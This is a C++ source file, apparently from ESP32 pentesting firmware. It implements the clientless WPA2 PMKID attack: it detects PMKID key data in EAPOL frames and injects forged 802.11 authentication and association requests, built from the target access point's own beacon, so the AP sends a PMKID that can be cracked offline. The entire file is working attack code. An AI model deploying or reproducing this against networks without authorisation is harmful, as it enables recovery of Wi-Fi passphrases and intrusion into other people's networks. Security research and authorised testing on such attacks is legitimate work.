// IEEE 802.11i PMKID KDE detection and minimal clientless Auth+Assoc probe.
//
// Isolated in wifi_toolkit/ so original Bruce sniffer/attack files only need
// one-line hooks.

#include "wt_pmkid.h"

#include <esp_wifi.h>
#include <string.h>

#include "core/wifi/wifi_common.h"

static bool isEapolLlcAt(const uint8_t *payload, int len, int off) {
    if (off < 0 || len < off + 8) return false;
    return payload[off + 0] == 0xAA && payload[off + 1] == 0xAA && payload[off + 2] == 0x03 &&
           payload[off + 3] == 0x00 && payload[off + 4] == 0x00 && payload[off + 5] == 0x00 &&
           payload[off + 6] == 0x88 && payload[off + 7] == 0x8E;
}

int wtEapolLlcOffset(const uint8_t *payload, int len) {
    if (!payload || len < 36) return -1;
    if (isEapolLlcAt(payload, len, 24)) return 24;
    if (isEapolLlcAt(payload, len, 26)) return 26;
    return -1;
}

bool wtHasEapolPmkid(const uint8_t *payload, int len) {
    int llcOff = wtEapolLlcOffset(payload, len);
    if (llcOff < 0) return false;

    int eapolOff = llcOff + 8;
    // EAPOL header (4 B): version (1..3), type (0x03 = Key), body len (2 B BE).
    if (len < eapolOff + 4 + 95) return false;
    uint8_t ver = payload[eapolOff + 0];
    uint8_t etype = payload[eapolOff + 1];
    if (ver < 1 || ver > 3 || etype != 0x03) return false;

    int keyOff = eapolOff + 4;
    // Key Information at keyOff + 1..2: M1 has ACK=1, MIC=0, Install=0.
    uint16_t keyInfo = ((uint16_t)payload[keyOff + 1] << 8) | payload[keyOff + 2];
    bool install = (keyInfo & (1U << 6)) != 0;
    bool ack = (keyInfo & (1U << 7)) != 0;
    bool mic = (keyInfo & (1U << 8)) != 0;
    if (!(ack && !mic && !install)) return false;

    // Key Data Length at keyOff + 93..94; Key Data starts at keyOff + 95.
    uint16_t keyDataLen = ((uint16_t)payload[keyOff + 93] << 8) | payload[keyOff + 94];
    int keyDataStart = keyOff + 95;
    int available = len - keyDataStart;
    if (available < 22 || keyDataLen < 22) return false;
    int keyDataEnd = keyDataStart + (keyDataLen < available ? (int)keyDataLen : available);

    int pos = keyDataStart;
    while (pos + 2 <= keyDataEnd) {
        uint8_t tag = payload[pos];
        if (tag == 0x00) {
            pos += 1; // 0x00 padding byte in Key Data
            continue;
        }
        uint8_t vlen = payload[pos + 1];
        if (pos + 2 + vlen > keyDataEnd) break;
        if (tag == 0xDD && vlen >= 20 && payload[pos + 2] == 0x00 && payload[pos + 3] == 0x0F &&
            payload[pos + 4] == 0xAC && payload[pos + 5] == 0x04) {
            bool nonZero = false;
            for (int i = 0; i < 16; i++) {
                if (payload[pos + 6 + i] != 0) {
                    nonZero = true;
                    break;
                }
            }
            if (nonZero) return true;
        }
        pos += 2 + vlen;
    }
    return false;
}

static const uint8_t *findBeaconIe(const uint8_t *frame, size_t len, uint8_t targetTag, uint8_t &outLen) {
    outLen = 0;
    // Beacon / ProbeResp: 24-byte MAC header + 12-byte fixed params = 36 bytes.
    if (!frame || len < 38) return nullptr;
    size_t pos = 36;
    while (pos + 2 <= len) {
        uint8_t tag = frame[pos];
        uint8_t ieLen = frame[pos + 1];
        if (pos + 2 + ieLen > len) break;
        if (tag == targetTag) {
            outLen = ieLen;
            return frame + pos + 2;
        }
        pos += 2 + ieLen;
    }
    return nullptr;
}

bool wtSendPmkidProbe(const uint8_t bssid[6], const char *fallbackSsid,
                      const uint8_t *beaconFrame, size_t beaconLen) {
    if (!bssid) return false;

    uint8_t staMac[6] = {0};
    if (esp_wifi_get_mac(WIFI_IF_STA, staMac) != ESP_OK) return false;

    // 1. Open System Authentication Request (30 bytes)
    uint8_t authFrame[30] = {
        0xB0, 0x00,             // FC: Management / Authentication
        0x3A, 0x01,             // Duration
        0, 0, 0, 0, 0, 0,       // Addr1: BSSID
        0, 0, 0, 0, 0, 0,       // Addr2: STA MAC
        0, 0, 0, 0, 0, 0,       // Addr3: BSSID
        0x00, 0x00,             // Seq ctrl
        0x00, 0x00,             // Auth Algorithm: Open System (0)
        0x01, 0x00,             // Auth Seq: 1
        0x00, 0x00,             // Status Code: 0
    };
    memcpy(authFrame + 4, bssid, 6);
    memcpy(authFrame + 10, staMac, 6);
    memcpy(authFrame + 16, bssid, 6);

    if (wifiRawTx(WIFI_IF_STA, authFrame, sizeof(authFrame), 2) != ESP_OK) {
        return false;
    }

    vTaskDelay(pdMS_TO_TICKS(30));

    // 2. Association Request (using AP's own SSID & RSN IEs from beacon when available)
    uint8_t ssidLen = 0;
    const uint8_t *ssidBytes = findBeaconIe(beaconFrame, beaconLen, 0x00, ssidLen);
    if ((!ssidBytes || ssidLen == 0) && fallbackSsid && fallbackSsid[0] != '\0') {
        size_t flen = strlen(fallbackSsid);
        ssidLen = (uint8_t)(flen > 32 ? 32 : flen);
        ssidBytes = reinterpret_cast<const uint8_t *>(fallbackSsid);
    }
    if (ssidLen > 32) ssidLen = 32;

    uint8_t rsnLen = 0;
    const uint8_t *rsnBytes = findBeaconIe(beaconFrame, beaconLen, 0x30, rsnLen);
    // Standard WPA2-PSK CCMP RSN IE body (20 bytes) as fallback
    static const uint8_t kDefaultRsn[20] = {
        0x01, 0x00,             // RSN Version 1
        0x00, 0x0F, 0xAC, 0x04, // Group Cipher: CCMP
        0x01, 0x00,             // Pairwise Cipher Count: 1
        0x00, 0x0F, 0xAC, 0x04, // Pairwise Cipher: CCMP
        0x01, 0x00,             // AKM Suite Count: 1
        0x00, 0x0F, 0xAC, 0x02, // AKM Suite: PSK
        0x00, 0x00,             // RSN Capabilities
    };
    if (!rsnBytes || rsnLen < 20 || rsnLen > 64) {
        rsnBytes = kDefaultRsn;
        rsnLen = sizeof(kDefaultRsn);
    }

    uint8_t assoc[192];
    size_t pos = 0;
    // 802.11 MAC header (24 bytes)
    assoc[pos++] = 0x00; // FC: Management / Association Request
    assoc[pos++] = 0x00;
    assoc[pos++] = 0x3A; // Duration
    assoc[pos++] = 0x01;
    memcpy(assoc + pos, bssid, 6);  pos += 6;
    memcpy(assoc + pos, staMac, 6); pos += 6;
    memcpy(assoc + pos, bssid, 6);  pos += 6;
    assoc[pos++] = 0x10; // Seq ctrl
    assoc[pos++] = 0x00;
    // Fixed parameters (4 bytes): Capability Info + Listen Interval
    assoc[pos++] = 0x31; // ESS | Privacy | Short Preamble
    assoc[pos++] = 0x04; // Short Slot Time
    assoc[pos++] = 0x0A; // Listen Interval = 10
    assoc[pos++] = 0x00;
    // SSID IE
    assoc[pos++] = 0x00;
    assoc[pos++] = ssidLen;
    if (ssidLen > 0 && ssidBytes) {
        memcpy(assoc + pos, ssidBytes, ssidLen);
        pos += ssidLen;
    }
    // Supported Rates IE
    static const uint8_t kRates[] = {0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C};
    memcpy(assoc + pos, kRates, sizeof(kRates));
    pos += sizeof(kRates);
    // Extended Supported Rates IE
    static const uint8_t kExtRates[] = {0x32, 0x04, 0x0C, 0x12, 0x18, 0x60};
    memcpy(assoc + pos, kExtRates, sizeof(kExtRates));
    pos += sizeof(kExtRates);
    // RSN IE (copied from AP beacon or standard WPA2-PSK CCMP)
    if (pos + 2 + rsnLen <= sizeof(assoc)) {
        assoc[pos++] = 0x30;
        assoc[pos++] = rsnLen;
        memcpy(assoc + pos, rsnBytes, rsnLen);
        pos += rsnLen;
    }

    return wifiRawTx(WIFI_IF_STA, assoc, (int)pos, 2) == ESP_OK;
}
